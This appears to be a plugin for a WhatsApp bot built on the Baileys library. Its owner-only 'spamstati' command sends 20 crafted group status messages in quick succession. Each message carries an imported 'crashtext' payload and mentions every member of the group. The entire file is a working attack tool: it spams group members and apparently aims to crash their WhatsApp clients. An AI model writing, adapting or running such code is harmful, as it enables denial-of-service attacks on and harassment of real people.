import { proto } from '@whiskeysockets/baileys'
import crypto from 'crypto'
import crash from './crashtext.cjs'
const { crashtext } = crash

let handler = async (m, { conn, participants }) => {

    if (!m.isGroup)
        return m.reply('Usa questo comando in un gruppo.')

    const users = participants
        .map(p => conn.decodeJid(p.id))
        .filter(Boolean)

    for (let i = 0; i < 20; i++) {

        const messageSecret = crypto.randomBytes(32)

        // Costruzione manuale del messaggio di testo
        const content = proto.Message.fromObject({
            extendedTextMessage: {
                text: 'chat.whatsapp.com' + crashtext,
                contextInfo: {
                    mentionedJid: users
                }
            },
            messageContextInfo: {
                messageSecret
            }
        })

        // Costruzione manuale del groupStatusMessageV2
        const message = proto.Message.fromObject({
            messageContextInfo: {
                messageSecret
            },

            groupStatusMessageV2: {
                message: content
            }
        })

        await conn.relayMessage(
            m.chat,
            message,
            {
                messageId: crypto.randomBytes(16).toString('hex')
            }
        )

        await new Promise(resolve =>
            setTimeout(resolve, 500)
        )
    }
}

handler.help = ['statogrupp']
handler.tags = ['owner']
handler.command = ['spamstati']
handler.owner = true

export default handler